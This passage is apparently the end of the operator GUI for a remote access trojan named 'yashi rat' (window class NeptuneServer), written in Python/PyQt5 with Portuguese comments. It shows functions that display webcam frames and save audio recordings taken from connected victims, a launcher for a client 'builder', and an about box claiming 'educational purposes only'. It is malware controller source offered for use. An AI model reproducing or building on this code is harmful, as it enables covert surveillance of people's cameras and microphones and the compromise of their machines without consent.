                pixmap = pixmap.scaledToWidth(self.webcam_display.width())
                
            self.webcam_display.setPixmap(pixmap)
            
        except Exception as e:
            print(f"Error displaying webcam frame: {e}")
            
    def save_audio_data(self, audio_data):
        """Salva dados de áudio"""
        # Gera nome de arquivo
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = f"recording_{timestamp}.wav"
        
        # Salva arquivo
        with open(filename, "wb") as f:
            f.write(audio_data)
            
        # Adiciona à lista
        self.recordings_list.addItem(filename)
        self.log_message(f"Audio recording saved: {filename}")
        
    def open_builder(self):
        """Abre o construtor de clientes"""
        try:
            import sys
            import os
            sys.path.append(os.path.dirname(os.path.abspath(__file__)))
            from builder.builder_gui import main
            
            # Fecha a janela atual
            self.close()
            
            # Abre o builder
            main()
            
        except ImportError as e:
            QMessageBox.critical(self, "Error", f"Cannot open builder: {e}")
        
    def show_about(self):
        """Mostra informação sobre o programa"""
        QMessageBox.about(self, "About yashi rat",
                         """yashi rat
                         
Version: 2.0.0
Developer: @OrcryptDr
Build: Professional Edition
                         
Educational purposes only.
Do not use for illegal activities.""")
                         
    def closeEvent(self, event):
        """Lida com o fechamento da janela"""
        reply = QMessageBox.question(self, "Exit", 
                                   "Are you sure you want to exit?\nAll connections will be closed.",
                                   QMessageBox.Yes | QMessageBox.No)
        
        if reply == QMessageBox.Yes:
            # Para o servidor
            if self.server:
                self.server.stop()
                
            # Fecha o banco de dados
            self.db.close()
            
            event.accept()
        else:
            event.ignore()

def main():
    app = QApplication(sys.argv)
    app.setStyle('Fusion')
    
    # Aplica tema escuro
    app.setStyleSheet(qdarkstyle.load_stylesheet_pyqt5())
    
    window = NeptuneServer()
    window.show()
    
    sys.exit(app.exec_())

if __name__ == "__main__":
    main()